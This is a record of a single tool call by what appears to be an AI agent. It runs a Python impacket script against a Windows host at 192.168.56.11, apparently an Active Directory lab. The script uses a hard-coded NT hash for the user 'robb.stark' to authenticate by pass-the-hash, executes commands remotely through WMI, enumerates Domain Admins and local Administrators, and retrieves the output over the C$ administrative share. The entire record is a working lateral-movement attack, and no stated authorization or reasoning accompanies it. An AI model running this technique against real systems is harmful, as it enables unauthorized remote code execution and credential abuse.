# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 timeout 240 python3 - \u003c\u003c'PY'\nimport time, traceback\nfrom binascii import unhexlify\nfrom impacket.smbconnection import SMBConnection\nfrom impacket.dcerpc.v5.dcomrt import DCOMConnection\nfrom impacket.dcerpc.v5.dcom import wmi\nfrom impacket.dcerpc.v5.dtypes import NULL\n\nIP=\"192.168.56.11\"; NT=\"831486ac7f26860c9e2f51ac91e1a07a\"\n\ndef wmiexec(cmd, outfile):\n    dcom=DCOMConnection(IP, username='robb.stark', password='', domain='NORTH', lmhash='', nthash=NT, oxidResolver=True, doKerberos=False)\n    iInterface=dcom.CoCreateInstanceEx(wmi.CLSID_WbemLevel1Login, wmi.IID_IWbemLevel1Login)\n    iWbemLevel1Login=wmi.IWbemLevel1Login(iInterface)\n    iWbemServices=iWbemLevel1Login.NTLMLogin('//./root/cimv2', NULL, NULL)\n    win32Process,_=iWbemServices.GetObject('Win32_Process')\n    full='cmd.exe /Q /c %s \u003e C:\\\\Windows\\\\Temp\\\\%s 2\u003e\u00261' % (cmd, outfile)\n    proc=win32Process.Create(full, 'C:\\\\Windows\\\\System32\\\\', None)\n    print(\"  [wmi] returnValue=%s pid=%s\" % (proc.ReturnValue, getattr(proc,'ProcessId','?')), flush=True)\n    time.sleep(4)\n    dcom.disconnect()\n    s=SMBConnection(IP,IP,sess_port=445,timeout=20); s.login(\"robb.stark\",\"\",\"NORTH\",\"\",unhexlify(NT))\n    data=b\"\"\n    def cb(d):\n        nonlocal data\n        data+=d\n    try:\n        s.getFile(\"C$\",\"Windows\\\\Temp\\\\%s\"%outfile, cb)\n    except Exception as e:\n        print(\"  [read err]\", repr(e)[:100], flush=True)\n    s.close()\n    return data.decode(\"utf-8\",\"replace\")\n\nfor label,cmd,out in [(\"whoami/hostname\",'whoami \u0026 hostname',\"w1.txt\"),\n                      (\"Domain Admins\",'net group \"Domain Admins\" /domain',\"w2.txt\"),\n                      (\"local Administrators\",'net localgroup Administrators',\"w3.txt\")]:\n    print(\"=== %s ===\" % label, flush=True)\n    try:\n        print(wmiexec(cmd,out), flush=True)\n    except Exception:\n        traceback.print_exc()\nPY","timeout":300},"identifier":"wmi_exec_dc11"}
```

